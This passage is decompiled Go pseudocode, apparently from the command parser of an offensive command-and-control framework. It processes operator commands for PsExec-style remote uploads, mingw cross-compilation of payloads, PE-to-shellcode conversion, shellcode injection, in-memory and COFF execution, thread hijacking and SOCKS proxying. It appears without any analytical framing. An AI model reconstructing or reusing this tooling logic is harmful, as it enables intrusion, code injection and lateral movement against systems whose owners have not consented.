              v1291 = `os/exec.(*Cmd).Output`(v539);
              if ( v1291._1.tab != nullptr )
              {
                array = v1291._0.array;
                v729 = v1291._0.len;
                cap = v1291._0.cap;
                v1228 = ((_2__QWORDs (__golang *)(void *))*((_QWORD *)v1291._1.tab + 3))(v1291._1.data);
                v960 = 0;
                v961 = 0;
                v540 = runtime.convTstring(v1228._0, v1228._1);
                *(_QWORD *)&v960 = &RTYPE_string;
                *((_QWORD *)&v960 + 1) = v540;
                v541 = runtime.convTslice(array, v729, cap);
                *(_QWORD *)&v961 = &`RTYPE_[]uint8`;
                *((_QWORD *)&v961 + 1) = v541;
                v1214 = fmt.Sprintf("Do you have mingw-w32 installed?: %s: %s", 40, &v960, 2, 2);
                v819 = v1214._1;
                v952 = (uint8 *)v1214._0;
                v1003 = (`struct { F uintptr; .autotmp_506 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_504 string }`);
                v1003->.F = (uintptr)main.parse_bgr_cmd.func7;
                v1003->.autotmp_506.len = v819;
                if ( dword_B89DB0 == 0 )
                {
                  v542 = v952;
LABEL_1188:
                  v1003->.autotmp_506.str = v542;
                  runtime.newproc(v1003);
                  v544 = v741;
                  v545 = v902;
LABEL_1203:
                  v741 = v544;
                  v902 = v545;
                  os.Remove(v867, v694);
                  os.Remove(v923, v780);
                  os.Remove(v900, v738);
                  v965[0] = v926;
                  v965[1] = v785;
                  v965[2] = v919;
                  v965[3] = v776;
                  v965[4] = &unk_910A68;
                  v965[5] = 1;
                  v965[6] = v853;
                  v965[7] = v679;
                  v965[8] = " => ";
                  v965[9] = 4;
                  v965[10] = v855;
                  v965[11] = v681;
                  v1218 = runtime.concatstrings(0, v965, 6, 6);
                  v926 = (char *)v1218._0;
                  v785 = v1218._1;
                  memset(v977, 0, sizeof(v977));
                  v560 = *v947;
                  v977[1] = v947[1];
                  v977[0] = v560;
                  v977[3] = 1;
                  v977[2] = &unk_910A68;
                  v561 = v947[2];
                  v977[5] = v947[3];
                  v977[4] = v561;
                  v977[7] = 1;
                  v977[6] = &unk_910A68;
                  v977[9] = v681;
                  v977[8] = v855;
                  v977[11] = 1;
                  v977[10] = &unk_910A68;
                  v977[13] = v679;
                  v977[12] = v853;
                  v977[15] = 1;
                  v977[14] = &unk_910A68;
                  v977[17] = v741;
                  v977[16] = v902;
                  v1219 = runtime.concatstrings(0, v977, 9, 9);
                  v885 = (const char *)v1219._0;
                  v719 = v1219._1;
                  v1284 = strings.genSplit(v1219._0, v1219._1, &unk_910A68, 1, 0, -1);
                  v865 = (_QWORD *)v1284._0;
                  v692 = v1284._1;
                  v693 = (char *)v1284._2;
                  v1290 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v902, v741);
                  if ( v1290._3 == 0 )
                  {
                    v1006 = `crypto/md5.Sum`(v1290._0, v1290._1, v1290._2);
                    v820 = v1006;
                    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
                      `sync.(*Mutex).lockSlow`(&stru_B898E8);
                    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v987, v989)._1 != 0 )
                    {
                      v564 = (_QWORD *)runtime.mapaccess1_faststr(
                                         &`RTYPE_map[string]interface {}`,
                                         qword_B590B0,
                                         v987,
                                         v989);
                      if ( (RTYPE *)*v564 != &`RTYPE_map[string]interface {}` )
                        runtime.panicdottypeE(*v564, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                      v565 = (_QWORD *)runtime.mapaccess1_faststr(
                                         &`RTYPE_map[string]interface {}`,
                                         v564[1],
                                         "b_h_name",
                                         8);
                      if ( (RTYPE *)*v565 != &RTYPE_string )
                        runtime.panicdottypeE(*v565, &RTYPE_string, &`RTYPE_interface {}`);
                      v566 = (__int64 *)v565[1];
                      v563 = *v566;
                      v562 = v566[1];
                    }
                    else
                    {
                      v562 = 0;
                      v563 = 0;
                    }
                    v567 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
                    if ( (_DWORD)v567 != 0 )
                    {
                      v757 = v562;
                      v908 = v563;
                      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v567);
                      v562 = v757;
                      v563 = v908;
                    }
                    v962 = 0;
                    v963 = 0;
                    v964 = 0;
                    v568 = runtime.convTstring(v563, v562);
                    *(_QWORD *)&v962 = &RTYPE_string;
                    *((_QWORD *)&v962 + 1) = v568;
                    v569 = runtime.convTstring(v855, v681);
                    *(_QWORD *)&v963 = &RTYPE_string;
                    *((_QWORD *)&v963 + 1) = v569;
                    v570 = runtime.convTnoptr(&`RTYPE_[16]uint8`, &v820);
                    *(_QWORD *)&v964 = &`RTYPE_[16]uint8`;
                    *((_QWORD *)&v964 + 1) = v570;
                    v1220 = fmt.Sprintf("[PSEXEC] Host: %s | File: %s | MD5: %x", 38, &v962, 3, 3);
                    main.updwload_logger(v1220._0, v1220._1, "upload.log", 10);
                  }
                  v142 = v785;
                  v143 = v926;
                  v40 = v719;
                  v144 = v885;
                  v145 = v693;
                  v146 = v692;
                  v147 = v865;
                  goto LABEL_1215;
                }
LABEL_1187:
                v543 = runtime.gcWriteBarrier1();
                v542 = v952;
                *v543 = v952;
                goto LABEL_1188;
              }
              File = os.ReadFile(v900, v738, v1291._0.cap, 0, v1291._1.data);
              if ( File._3 == 0 )
              {
                v1215 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, File._0, File._1, File._2);
                v545 = v1215._0;
                v544 = v1215._1;
                goto LABEL_1203;
              }
              v1227 = ((_2__QWORDs (__golang *)(_QWORD, _QWORD))*(_QWORD *)(File._3 + 24LL))(File._4, File._1);
              v819 = v1227._1;
              v952 = (uint8 *)v1227._0;
              v1004 = (`struct { F uintptr; .autotmp_507 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_505 string }`);
              v1004->.F = (uintptr)main.parse_bgr_cmd.func8;
              v1004->.autotmp_507.len = v819;
              if ( dword_B89DB0 == 0 )
              {
                v546 = v952;
LABEL_1194:
                v1004->.autotmp_507.str = v546;
                v548 = runtime.newproc(v1004);
                v654 = 0;
                v953 = 0;
                runtime.deferreturn(v548, v550, v549, v551, v552, v553, v554, v555, v556);
                result._0 = v654;
                result._2 = v953._1;
                result._1 = v953._0;
                return result;
              }
            }
            else
            {
              if ( *(_WORD *)v995 != 13944 || *(_BYTE *)(v995 + 2) != 52 )
                goto LABEL_1223;
              qmemcpy(v981, unk_91C208, 288);
              v981[0] = v923;
              v981[1] = v780;
              v981[2] = v867;
              v981[3] = v694;
              v981[32] = v900;
              v981[33] = v738;
              v557 = (`os/exec.Cmd` *)`os/exec.Command`("x86_64-w64-mingw32-gcc", 22, v981, 18, 18);
              v1293 = `os/exec.(*Cmd).Output`(v557);
              if ( v1293._1.tab != nullptr )
              {
                v730 = v1293._0.cap;
                v728 = v1293._0.len;
                v894 = v1293._0.array;
                v1230 = ((_2__QWORDs (__golang *)(void *))*((_QWORD *)v1293._1.tab + 3))(v1293._1.data);
                v960 = 0;
                v961 = 0;
                v558 = runtime.convTstring(v1230._0, v1230._1);
                *(_QWORD *)&v960 = &RTYPE_string;
                *((_QWORD *)&v960 + 1) = v558;
                v559 = runtime.convTslice(v894, v728, v730);
                *(_QWORD *)&v961 = &`RTYPE_[]uint8`;
                *((_QWORD *)&v961 + 1) = v559;
                v1216 = fmt.Sprintf("Do you have mingw-w64 installed?: %s: %s", 40, &v960, 2, 2);
                v819 = v1216._1;
                v952 = (uint8 *)v1216._0;
                v1003 = (`struct { F uintptr; .autotmp_506 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_506 string }`);
                v1003->.F = (uintptr)main.parse_bgr_cmd.func9;
                v1003->.autotmp_506.len = v819;
                if ( dword_B89DB0 == 0 )
                {
                  v542 = v952;
                  goto LABEL_1188;
                }
                goto LABEL_1187;
              }
              v1294 = os.ReadFile(v900, v738, v1293._0.cap, 0, v1293._1.data);
              if ( v1294._3 == 0 )
              {
                v1217 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v1294._0, v1294._1, v1294._2);
                v545 = v1217._0;
                v544 = v1217._1;
                goto LABEL_1203;
              }
              v1229 = ((_2__QWORDs (__golang *)(_QWORD, _QWORD))*(_QWORD *)(v1294._3 + 24LL))(v1294._4, v1294._1);
              v819 = v1229._1;
              v952 = (uint8 *)v1229._0;
              v1004 = (`struct { F uintptr; .autotmp_507 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_507 string }`);
              v1004->.F = (uintptr)main.parse_bgr_cmd.func10;
              v1004->.autotmp_507.len = v819;
              if ( dword_B89DB0 == 0 )
              {
                v546 = v952;
                goto LABEL_1194;
              }
            }
            v547 = runtime.gcWriteBarrier1();
            v546 = v952;
            *v547 = v952;
            goto LABEL_1194;
          }
        }
        runtime.deferreturn(v522, v524, v523, v525, v526, v527, v528, v529, v530);
        result._0 = v654;
        result._2 = v953._1;
        result._1 = v953._0;
        return result;
      }
    }
    else
    {
      if ( *(_WORD *)v995 != 13944 || *(_BYTE *)(v995 + 2) != 52 )
        goto LABEL_1223;
      v171 = (_QWORD *)runtime.mapaccess1_faststr(
                         &`RTYPE_map[string]map[string][]uint8`,
                         qword_B59158,
                         "stage_core_rtl",
                         14);
      v172 = (signed __int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]uint8`, *v171, &unk_84C120, 3);
      v868.cap = *v172;
      v700 = v172[1];
      v702 = v172[2];
      v1241 = runtime.stringtoslicebyte(v832);
      v863 = v1241._0;
      v690 = v1241._2;
      v174 = `encoding/hex.Decode`(v1241._0, v1241._1, v173, v690, v690);
      if ( v690 < v174 )
        runtime.panicSliceAcap(v174, v161, v174);
      if ( v161 == 0 )
      {
        v745 = v174;
        v175 = 0;
        v176 = 0;
        v177 = 0;
        while ( 1 )
        {
          v741 = v176;
          v902 = v177;
          if ( v174 <= v175 )
            break;
          v751 = v175;
          v956 = 0;
          v488 = *(unsigned __int8 *)(v175 + v863);
          *(_QWORD *)&v956 = &RTYPE_uint8;
          *((_QWORD *)&v956 + 1) = (char *)&unk_B2D6C0 + 8 * v488;
          v1204 = fmt.Sprintf("\\x%02x", 6, &v956, 1, 1);
          v1205 = runtime.concatstring2(0, v902, v741, v1204._0, v1204._1);
          v175 = v751 + 1;
          v176 = v1205._1;
          v177 = v1205._0;
          v174 = v745;
        }
        v1206 = main.convert_shellcode(v868.cap, v700, v702, 0);
        runtime.concatstring4(v831, sX48X83Xe4Xf0.str, sX48X83Xe4Xf0.len, v859, v685, v902, v741, v1206._0, v1206._1);
        goto LABEL_1155;
      }
    }
    v654 = 0;
    v953._0 = "(err - payload generation)";
    v953._1 = 26;
    runtime.deferreturn((unsigned int)"(err - payload generation)", v161, v160, v162, v163, v164, v165, v166, v167);
    result._0 = v654;
    result._2 = v953._1;
    result._1 = v953._0;
    return result;
  }
LABEL_512:
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  v178 = v581[1];
  v179 = *v581;
  if ( v178 == 12 && *(_QWORD *)v179 == 0x6665727072616873LL && *(_DWORD *)(v179 + 8) == 1952671084
    || v178 == 11
    && *(_QWORD *)v179 == 0x6C6E697072616873LL
    && *(_WORD *)(v179 + 8) == 28265
    && *(_BYTE *)(v179 + 10) == 101
    || v178 == 5 && *(_DWORD *)v179 == 1684107116 && *(_BYTE *)(v179 + 4) == 114
    || v178 == 7 && *(_DWORD *)v179 == 1701668205 && *(_WORD *)(v179 + 4) == 25976 && *(_BYTE *)(v179 + 6) == 99
    || v178 == 13
    && *(_QWORD *)v179 == 0x5F636578656D656DLL
    && *(_DWORD *)(v179 + 8) == 1851878499
    && *(_BYTE *)(v179 + 12) == 103 )
  {
    if ( v29 < 3 )
      goto LABEL_981;
    v813 = v17;
    v946 = v581;
    v812 = v29;
    v1105 = runtime.concatstring3(0, v179, v178, &unk_910A68, 1, v581[2], v581[3]);
    v596 = (char *)v1105._0;
    v597 = v1105._1;
    v180 = v812;
    if ( v812 > 3 )
    {
      v811 = v1105._1;
      v945 = (uint8 *)v1105._0;
      v1106 = strings.Join(v946 + 6, v812 - 3, v813 - 3, &unk_910A68, 1);
      v1107 = runtime.concatstring3(0, v945, v811, &unk_910A68, 1, v1106._0, v1106._1);
      v596 = (char *)v1107._0;
      v597 = v1107._1;
      v180 = v812;
    }
    v785 = v597;
    v926 = v596;
    v181 = v946;
    v182 = 0;
    v183 = nullptr;
    v184 = 0;
    v185 = 0;
    while ( v182 < v180 )
    {
      if ( v182 == 1 )
      {
        v478 = 1;
      }
      else
      {
        ++v185;
        v478 = v182;
        v479 = 2 * v182;
        v480 = (uint8 *)v181[v479];
        v481 = v181[v479 + 1];
        if ( (unsigned __int64)v183 < v185 )
        {
          v819 = v181[v479 + 1];
          v952 = v480;
          v818 = v478;
          v482 = runtime.growslice(1, &RTYPE_string);
          v180 = v812;
          v181 = v946;
          v478 = v818;
          v480 = v952;
          v481 = v819;
          v184 = v482;
          v185 = v483;
          v183 = v484;
        }
        v485 = 16 * (v185 - 1);
        *(_QWORD *)(v184 + v485 + 8) = v481;
        if ( dword_B89DB0 != 0 )
        {
          v486 = v480;
          v487 = runtime.gcWriteBarrier2();
          *v487 = v486;
          v487[1] = *(void **)(v184 + v485);
          v480 = v486;
        }
        *(_QWORD *)(v184 + v485) = v480;
      }
      v182 = v478 + 1;
    }
    v789 = v183;
    v788 = v185;
    v928 = (_QWORD *)v184;
    v1203 = strings.Join(v184, v185, v183, &unk_910A68, 1);
    v107 = v655;
    LODWORD(v108) = v674;
    LODWORD(v109) = v846;
    v22 = v785;
    v18 = v926;
    v17 = v789;
    v40 = v1203._1;
    v25 = (const char *)v1203._0;
    v29 = v788;
    v581 = v928;
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 8 )
  {
    v186 = *v581;
    if ( *(_QWORD *)*v581 == 0x6365786566666F63LL )
    {
      if ( v29 < 3 )
        goto LABEL_981;
      v810 = v17;
      v809 = v29;
      v944 = v581;
      v1108 = runtime.concatstring3(0, v186, 8, &unk_910A68, 1, v581[2], v581[3]);
      v598 = (char *)v1108._0;
      v599 = v1108._1;
      if ( v809 > 3 )
      {
        v808 = v1108._1;
        v943 = (uint8 *)v1108._0;
        v1109 = strings.Join(v944 + 6, v809 - 3, v810 - 3, &unk_910A68, 1);
        v1110 = runtime.concatstring3(0, v943, v808, &unk_910A68, 1, v1109._0, v1109._1);
        v598 = (char *)v1110._0;
        v599 = v1110._1;
      }
      v785 = v599;
      v926 = v598;
      v187 = v997;
      if ( v997 == 3 )
      {
        if ( *(_WORD *)v995 == 14456 && *(_BYTE *)(v995 + 2) == 54 )
        {
          v188 = runtime.growslice(1, &RTYPE_string);
          *(_QWORD *)(v188 + 8) = 7;
          if ( dword_B89DB0 != 0 )
          {
            v190 = *(void **)v188;
            *runtime.gcWriteBarrier1() = v190;
          }
          *(_QWORD *)v188 = "_coffee";
          v187 = 3;
          v191 = 1;
          v192 = v188;
        }
        else if ( *(_WORD *)v995 == 13944 )
        {
          if ( *(_BYTE *)(v995 + 2) == 52 )
          {
            v193 = runtime.growslice(1, &RTYPE_string);
            *(_QWORD *)(v193 + 8) = 6;
            if ( dword_B89DB0 != 0 )
            {
              v194 = *(void **)v193;
              *runtime.gcWriteBarrier1() = v194;
            }
            *(_QWORD *)v193 = "coffee";
            v187 = 3;
            v191 = 1;
            v192 = v193;
          }
          else
          {
            v189 = 0;
            v191 = 0;
            v192 = 0;
          }
        }
        else
        {
          v189 = 0;
          v191 = 0;
          v192 = 0;
        }
      }
      else
      {
        v189 = 0;
        v191 = 0;
        v192 = 0;
      }
      v195 = qword_B4FB98 + v191;
      if ( v189 < qword_B4FB98 + v191 )
      {
        v807 = qword_B4FB98 + v191;
        v197 = runtime.growslice(qword_B4FB98, &RTYPE_string);
        v196 = v807;
        v195 = v198;
        v192 = v197;
      }
      else
      {
        v196 = qword_B4FB98 + v191;
      }
      v784 = v189;
      v782 = v195;
      v925 = v192;
      runtime.typedslicecopy(
        (unsigned int)&RTYPE_string,
        v192 + (((__int64)(v196 - qword_B4FB98 - v189) >> 63) & (16 * (v196 - qword_B4FB98))),
        v195 - (v196 - qword_B4FB98),
        (_DWORD)off_B4FB90,
        qword_B4FB98,
        v187,
        ((__int64)(v196 - qword_B4FB98 - v189) >> 63) & (16 * (v196 - qword_B4FB98)),
        (_DWORD)off_B4FB90,
        v195 - (v196 - qword_B4FB98),
        v1006._0[0]);
      v884 = main.return_appended_args(
               (__int64)"coffexec",
               8,
               (__int64)v944 + (((2 - (__int64)v810) >> 63) & 0x20),
               v809 - 2,
               (__int64)(v810 - 2),
               v925,
               v782,
               v784);
      v718 = v199;
      v1242 = strings.genSplit(v884, v199, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1242._0;
      v29 = v1242._1;
      v17 = (char *)v1242._2;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v22 = v785;
      v18 = v926;
      v40 = v718;
      v25 = (const char *)v884;
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 9 )
  {
    v200 = *v581;
    if ( *(_QWORD *)*v581 == 0x6163736572616873LL && *(_BYTE *)(v200 + 8) == 110 )
    {
      if ( v29 < 3 )
        goto LABEL_981;
      v942 = v581;
      v1111 = runtime.concatstring4(0, v200, 9, &unk_910A68, 1, v581[2], v581[3], unk_90EFF0, 1);
      v926 = (char *)v1111._0;
      v785 = v1111._1;
      v1112 = runtime.concatstring3(0, *v942, v942[1], &unk_910A68, 1, v942[4], v942[5]);
      v883 = (const char *)v1112._0;
      v717 = v1112._1;
      v1243 = strings.genSplit(v1112._0, v1112._1, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1243._0;
      v29 = v1243._1;
      v17 = (char *)v1243._2;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v22 = v785;
      v18 = v926;
      v40 = v717;
      v25 = v883;
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  v865 = v581;
  if ( v581[1] == 4 && *(_DWORD *)*v581 == 1819440483 )
  {
    if ( (unsigned __int64)v29 <= 2 )
      runtime.panicIndex(2, v29, v29);
    v806 = v22;
    v941 = v18;
    v805 = v17;
    v804 = v29;
    v849 = v581[4];
    v676 = v581[5];
    v1244 = strings.genSplit(v849, v676, L"/", 1, 0, -1);
    if ( v1244._1 == 0 )
      runtime.panicIndex(0, 0, 0);
    v851 = *(_QWORD *)v1244._0;
    v678 = *(_QWORD *)(v1244._0 + 8LL);
    v1245 = strings.genSplit(v851, v678, &unk_90EFD8, 1, 0, -1);
    if ( (__int64)v1245._1 < 2 )
    {
      v201 = 3;
      v203 = v678;
      v202 = &unk_84C12C;
      v204 = v851;
    }
    else
    {
      v201 = *(_QWORD *)(v1245._0 + 24LL);
      v202 = *(void **)(v1245._0 + 16LL);
      v203 = *(_QWORD *)(v1245._0 + 8LL);
      v204 = *(_QWORD *)v1245._0;
    }
    v677 = v201;
    v850 = v202;
    v678 = v203;
    v851 = v204;
    v1246 = strings.genSplit(v849, v676, L"/", 1, 0, -1);
    if ( v1246._1 == 0 )
      runtime.panicSliceB(1, 0);
    if ( v1246._1 == 1 )
    {
      v205 = 1;
      v206 = L"/";
    }
    else
    {
      v1113 = strings.Join((((1LL - v1246._2) >> 63) & 0x10uLL) + v1246._0, v1246._1 - 1LL, v1246._2 - 1LL, L"/", 1);
      v1114 = runtime.concatstring2(v827, L"/", 1, v1113._0, v1113._1);
      v206 = (const __int16 *)v1114._0;
      v205 = v1114._1;
    }
    if ( v865[3] == 6 && *(_DWORD *)(v207 = v865[2]) == 1932357486 && *(_WORD *)(v207 + 4) == 27763 )
      v208 = L"0";
    else
      v208 = (__int16 *)&unk_90EFF8;
    v976[0] = "curl ";
    v976[1] = 5;
    v976[2] = v208;
    v976[3] = 1;
    v976[4] = &unk_910A68;
    v976[5] = 1;
    v976[6] = v851;
    v976[7] = v678;
    v976[8] = &unk_910A68;
    v976[9] = 1;
    v976[10] = v850;
    v976[11] = v677;
    v976[12] = &unk_910A68;
    v976[13] = 1;
    v976[14] = v206;
    v976[15] = v205;
    v1115 = runtime.concatstrings(0, v976, 8, 8);
    v17 = v805;
    v22 = v806;
    v18 = v941;
    v107 = v655;
    LODWORD(v108) = v674;
    LODWORD(v109) = v846;
    v40 = v1115._1;
    v25 = (const char *)v1115._0;
    v581 = v865;
    v29 = v804;
  }
  if ( v581[1] == 14 )
  {
    v209 = *v581;
    if ( *(_QWORD *)*v581 == 0x5F6D6F746E616870LL
      && *(_DWORD *)(v209 + 8) == 1701996660
      && *(_WORD *)(v209 + 12) == 25697 )
    {
      if ( v29 < 6 )
        goto LABEL_981;
      memset(v978, 0, sizeof(v978));
      v210 = *v581;
      v978[1] = v581[1];
      v978[0] = v210;
      v978[3] = 1;
      v978[2] = &unk_910A68;
      v211 = v581[2];
      v978[5] = v581[3];
      v978[4] = v211;
      v978[7] = 1;
      v978[6] = &unk_910A68;
      v212 = v581[4];
      v978[9] = v581[5];
      v978[8] = v212;
      v978[11] = 1;
      v978[10] = &unk_910A68;
      v213 = v581[6];
      v978[13] = v581[7];
      v978[12] = v213;
      v978[15] = 1;
      v978[14] = &unk_910A68;
      v214 = v581[8];
      v978[17] = v581[9];
      v978[16] = v214;
      v978[19] = 1;
      v978[18] = unk_90EFF0;
      v1116 = runtime.concatstrings(0, v978, 10, 10);
      v926 = (char *)v1116._0;
      v785 = v1116._1;
      memset(v977, 0, sizeof(v977));
      v215 = *v865;
      v977[1] = v865[1];
      v977[0] = v215;
      v977[3] = 1;
      v977[2] = &unk_910A68;
      v216 = v865[2];
      v977[5] = v865[3];
      v977[4] = v216;
      v977[7] = 1;
      v977[6] = &unk_910A68;
      v217 = v865[4];
      v977[9] = v865[5];
      v977[8] = v217;
      v977[11] = 1;
      v977[10] = &unk_910A68;
      v218 = v865[6];
      v977[13] = v865[7];
      v977[12] = v218;
      v977[15] = 1;
      v977[14] = &unk_910A68;
      v219 = v865[10];
      v977[17] = v865[11];
      v977[16] = v219;
      v1117 = runtime.concatstrings(0, v977, 9, 9);
      v882 = (const char *)v1117._0;
      v716 = v1117._1;
      v1247 = strings.genSplit(v1117._0, v1117._1, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1247._0;
      v29 = v1247._1;
      v17 = (char *)v1247._2;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v22 = v785;
      v18 = v926;
      v40 = v716;
      v25 = v882;
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 11 )
  {
    v220 = *v581;
    if ( *(_QWORD *)*v581 == 0x7463656A6E696873LL && *(_WORD *)(v220 + 8) == 25951 && *(_BYTE *)(v220 + 10) == 120 )
    {
      if ( v29 < 4 )
        goto LABEL_981;
      v940 = v581;
      memset(v972, 0, sizeof(v972));
      v221 = *v581;
      v972[1] = v581[1];
      v972[0] = v221;
      v972[3] = 1;
      v972[2] = &unk_910A68;
      v222 = v581[2];
      v972[5] = v581[3];
      v972[4] = v222;
      v972[7] = 1;
      v972[6] = &unk_910A68;
      v223 = v581[4];
      v972[9] = v581[5];
      v972[8] = v223;
      v972[11] = 1;
      v972[10] = unk_90EFF0;
      v1118 = runtime.concatstrings(0, v972, 6, 6);
      v926 = (char *)v1118._0;
      v785 = v1118._1;
      v1119 = runtime.concatstring5(
                0,
                *v940,
                v940[1],
                (unsigned int)&unk_910A68,
                1,
                v940[2],
                v940[3],
                (unsigned int)&unk_910A68,
                1,
                v940[6],
                v940[7]);
      v952 = (uint8 *)v1119._0;
      v819 = v1119._1;
      v1289 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v940[6], v940[7]);
      if ( v1289._3 != 0 )
      {
        v654 = 0;
        v953._0 = "(err - invalid file encoding)";
        v953._1 = 29;
        runtime.deferreturn(
          (unsigned int)"(err - invalid file encoding)",
          v1289._1,
          v1289._2,
          v1289._3,
          v224,
          v225,
          v226,
          v227,
          v228);
        result._0 = v654;
        result._2 = v953._1;
        result._1 = v953._0;
        return result;
      }
      if ( v1289._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      if ( *(_BYTE *)v1289._0 != 77 )
        goto LABEL_607;
      if ( v1289._1 <= 1u )
        runtime.panicIndex(1, v1289._1, 1);
      if ( *(_BYTE *)(v1289._0 + 1LL) == 90 )
      {
        v1309 = main.pe2shellcode(v1289._0, v1289._1, v1289._2);
        if ( LOBYTE(v1309._6) == 0 )
        {
          v654 = 0;
          v953._0 = "(err - Shellcode file not supported)";
          v953._1 = 36;
          runtime.deferreturn(
            (unsigned int)"(err - Shellcode file not supported)",
            v1309._1,
            v1309._2,
            v1309._3,
            v1309._4,
            v1309._5,
            v1309._6,
            v1309._7,
            v1309._8);
          result._0 = v654;
          result._2 = v953._1;
          result._1 = v953._0;
          return result;
        }
        v743 = v1309._1;
        v904 = v1309._0;
        v1248 = bytes.Trim(v1309._3, v1309._4, v1309._5, &unk_910A88, 1);
        v868.len = v1248._0;
        v697 = v1248._1;
        v699 = v1248._2;
        v1120 = runtime.concatstring2(0, v926, v785, v904, v743);
        v926 = (char *)v1120._0;
        v785 = v1120._1;
        v1121 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v868.len, v697, v699);
        v1122 = runtime.concatstring3(0, *v940, v940[1], &unk_910A68, 1, v1121._0, v1121._1);
        v600 = (uint8 *)v1122._0;
        v601 = v1122._1;
        v229 = v785;
        v230 = v926;
      }
      else
      {
LABEL_607:
        v698 = v1289._1;
        v960 = 0;
        v961 = 0;
        v231 = runtime.convT64(v1289._1);
        *(_QWORD *)&v960 = &RTYPE_int;
        *((_QWORD *)&v960 + 1) = v231;
        v232 = runtime.convT64(v698);
        *(_QWORD *)&v961 = &RTYPE_int;
        *((_QWORD *)&v961 + 1) = v232;
        v1123 = fmt.Sprintf("[+] shellcode length : (0x%4X) %d bytes\n", 40, &v960, 2, 2);
        v1124 = runtime.concatstring2(0, v926, v785, v1123._0, v1123._1);
        v229 = v1124._1;
        v230 = (char *)v1124._0;
        v601 = v819;
        v600 = v952;
      }
      v785 = v229;
      v715 = v601;
      v881 = (const char *)v600;
      v926 = v230;
      v1249 = strings.genSplit(v600, v601, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1249._0;
      v29 = v1249._1;
      v17 = (char *)v1249._2;
      v107 = v655;
      LODWORD(v108) = v674;
      LODWORD(v109) = v846;
      v40 = v715;
      v22 = v785;
      v18 = v926;
      v25 = v881;
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  v926 = v18;
  v785 = v22;
  v693 = v17;
  v692 = v29;
  v865 = v581;
  if ( v581[1] != 5 || *(_DWORD *)*v581 != 1801678707 || *(_BYTE *)(*v581 + 4LL) != 115 )
  {
LABEL_638:
    if ( v581[1] == 10 && *(_QWORD *)*v581 == 0x74735F736B636F73LL && *(_WORD *)(*v581 + 8LL) == 28783 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898F0, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898F0);
      v1125 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59110, v987, v989);
      if ( v1125._1 != 0 )
      {
        if ( *(RTYPE **)v1125._0 != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*(_QWORD *)v1125._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v243 = (__int64 *)runtime.mapaccess1_faststr(
                            &`RTYPE_map[string]interface {}`,
                            *(_QWORD *)(v1125._0 + 8LL),
                            "proxy_socket",
                            12);
        v244 = *v243;
        v847 = v243[1];
        v245 = runtime.assertE2I(&RTYPE_net.Listener, v244);
        (*(void (__golang **)(__int64))(v245 + 40))(v847);
        runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B59110, v987, v989);
      }
      v246 = (__int64 *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B59118, v987, v989);
      v247 = *v246;
      v922 = *v246;
      v248 = v246[1];
      v779 = v248;
      v249 = 0;
      while ( v249 < v248 )
      {
        v748 = v249;
        v1198 = runtime.mapaccess2_faststr(
                  &`RTYPE_map[string]net.Conn`,
                  qword_B59128,
                  *(_QWORD *)(16 * v249 + v247),
                  *(_QWORD *)(16 * v249 + v247 + 8));
        if ( v1198._1 != 0 )
          (*(void (__golang **)(_QWORD))(*(_QWORD *)v1198._0 + 24LL))(*(_QWORD *)(v1198._0 + 8LL));
        v249 = v748 + 1;
        v247 = v922;
        v248 = v779;
      }
      v430 = 0;
      v431 = 10;
      v432 = "socks_stop";
      while ( 1 )
      {
        v819 = v431;
        v952 = (uint8 *)v432;
        if ( v430 >= v248 )
          break;
        v747 = v430;
        v1199 = runtime.mapaccess2_faststr(
                  &`RTYPE_map[string]string`,
                  qword_B59138,
                  *(_QWORD *)(16 * v430 + v247),
                  *(_QWORD *)(16 * v430 + v247 + 8));
        if ( v1199._1 != 0 )
        {
          v1200 = runtime.concatstring3(0, v952, v819, &unk_910A68, 1, *(_QWORD *)v1199._0, *(_QWORD *)(v1199._0 + 8LL));
          v434 = (const char *)v1200._0;
          v433 = v1200._1;
        }
        else
        {
          v433 = v819;
          v434 = (const char *)v952;
        }
        v247 = v922;
        v248 = v779;
        v431 = v433;
        v432 = v434;
        v430 = v747 + 1;
      }
      v435 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898F0, 1);
      if ( v435 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898F0, v435);
